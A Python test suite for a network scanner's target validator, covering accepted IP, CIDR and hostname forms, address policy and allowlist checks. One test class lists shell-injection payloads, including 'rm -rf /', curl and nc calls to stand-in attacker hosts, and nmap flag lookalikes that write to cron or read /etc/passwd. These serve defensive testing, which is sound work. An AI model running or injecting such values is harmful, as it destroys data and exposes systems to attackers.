"""Target validation — the boundary between user input and the scanner."""

from __future__ import annotations

import pytest

from app.config import settings
from app.scanner.targets import (
    TargetKind,
    TargetValidationError,
    validate_target,
)


class TestAcceptsLegitimateTargets:
    @pytest.mark.parametrize(
        ("raw", "expected"),
        [
            ("10.0.0.5", "10.0.0.5"),
            ("192.168.1.1", "192.168.1.1"),
            ("127.0.0.1", "127.0.0.1"),
            ("  10.10.10.5  ", "10.10.10.5"),  # surrounding whitespace is trimmed
        ],
    )
    def test_ipv4(self, raw: str, expected: str) -> None:
        target = validate_target(raw)
        assert target.kind is TargetKind.IPV4
        assert target.normalized == expected
        assert target.address_count == 1

    def test_ipv6(self) -> None:
        target = validate_target("fd00::1")
        assert target.kind is TargetKind.IPV6
        assert target.normalized == "fd00::1"

    @pytest.mark.parametrize(
        ("raw", "normalized", "count"),
        [
            ("10.0.0.0/24", "10.0.0.0/24", 256),
            ("192.168.1.0/30", "192.168.1.0/30", 4),
            # Host bits set: normalized to the network address rather than rejected.
            ("10.0.0.37/24", "10.0.0.0/24", 256),
        ],
    )
    def test_cidr(self, raw: str, normalized: str, count: int) -> None:
        target = validate_target(raw)
        assert target.kind is TargetKind.CIDR
        assert target.normalized == normalized
        assert target.address_count == count
        assert target.is_network

    @pytest.mark.parametrize(
        "raw", ["scanme.nmap.org", "target.htb", "web01.lab.local", "a-b.example.com"]
    )
    def test_hostname(self, raw: str) -> None:
        target = validate_target(raw)
        assert target.kind is TargetKind.HOSTNAME
        assert target.normalized == raw


class TestRejectsCommandInjection:
    """Injection payloads must be refused structurally, not sanitized away."""

    @pytest.mark.parametrize(
        "payload",
        [
            "10.0.0.5; rm -rf /",
            "10.0.0.5 && curl evil.example.com",
            "10.0.0.5 | nc attacker 4444",
            "10.0.0.5`whoami`",
            "10.0.0.5$(id)",
            "10.0.0.5\nnmap 8.8.8.8",
            "10.0.0.5 > /etc/passwd",
            "$(curl evil.example.com)",
            "10.0.0.5'",
            '10.0.0.5"',
            "10.0.0.5 --script=exploit",
            "10.0.0.5\\",
            "*",
            "10.0.0.{1,2}",
        ],
    )
    def test_shell_payloads_are_rejected(self, payload: str) -> None:
        with pytest.raises(TargetValidationError):
            validate_target(payload)

    @pytest.mark.parametrize(
        "payload",
        ["-oN /etc/cron.d/x", "--script=vuln", "-iL /etc/passwd"],
    )
    def test_option_lookalikes_are_rejected(self, payload: str) -> None:
        """A target starting with '-' would be parsed by nmap as a flag."""
        with pytest.raises(TargetValidationError):
            validate_target(payload)


class TestRejectsMalformedInput:
    @pytest.mark.parametrize(
        "payload",
        [
            "",
            "   ",
            "999.999.999.999",
            "10.0.0.5/33",
            "not a hostname",
            "..",
            "-leading-hyphen.com",
            "x" * 300,
        ],
    )
    def test_malformed(self, payload: str) -> None:
        with pytest.raises(TargetValidationError):
            validate_target(payload)

    def test_non_string(self) -> None:
        with pytest.raises(TargetValidationError):
            validate_target(None)  # type: ignore[arg-type]


class TestAddressPolicy:
    @pytest.mark.parametrize("payload", ["224.0.0.1", "239.255.255.250", "255.255.255.255"])
    def test_multicast_and_broadcast_rejected(self, payload: str) -> None:
        with pytest.raises(TargetValidationError):
            validate_target(payload)

    def test_reserved_space_rejected(self) -> None:
        with pytest.raises(TargetValidationError, match="Reserved"):
            validate_target("240.0.0.1")

    def test_oversized_range_rejected(self, restore_settings: None) -> None:
        settings.max_cidr_hosts = 256
        with pytest.raises(TargetValidationError, match="exceeds the configured limit"):
            validate_target("10.0.0.0/16")

    def test_range_at_the_limit_is_accepted(self, restore_settings: None) -> None:
        settings.max_cidr_hosts = 256
        assert validate_target("10.0.0.0/24").address_count == 256

    def test_public_targets_can_be_disabled(self, restore_settings: None) -> None:
        settings.allow_public_targets = False
        with pytest.raises(TargetValidationError, match="private/lab networks"):
            validate_target("8.8.8.8")
        # Private space still works when the restriction is on.
        assert validate_target("10.0.0.5").normalized == "10.0.0.5"


class TestNetworkAllowlist:
    def test_target_inside_allowlist_is_accepted(self, restore_settings: None) -> None:
        settings.allowed_target_networks = ["10.10.10.0/24"]
        assert validate_target("10.10.10.5").normalized == "10.10.10.5"

    def test_target_outside_allowlist_is_rejected(self, restore_settings: None) -> None:
        settings.allowed_target_networks = ["10.10.10.0/24"]
        with pytest.raises(TargetValidationError, match="outside the networks"):
            validate_target("192.168.1.5")

    def test_subnet_of_allowlist_is_accepted(self, restore_settings: None) -> None:
        settings.allowed_target_networks = ["10.0.0.0/8"]
        assert validate_target("10.1.2.0/24").normalized == "10.1.2.0/24"

    def test_supernet_of_allowlist_is_rejected(self, restore_settings: None) -> None:
        """A /8 is not "inside" an allowed /24 even though they overlap."""
        settings.allowed_target_networks = ["10.10.10.0/24"]
        with pytest.raises(TargetValidationError):
            validate_target("10.0.0.0/8")

    def test_hostnames_rejected_under_allowlist(self, restore_settings: None) -> None:
        """Resolution is attacker-influenced, so hostnames cannot be checked."""
        settings.allowed_target_networks = ["10.10.10.0/24"]
        with pytest.raises(TargetValidationError, match="supply an IP address"):
            validate_target("evil.example.com")
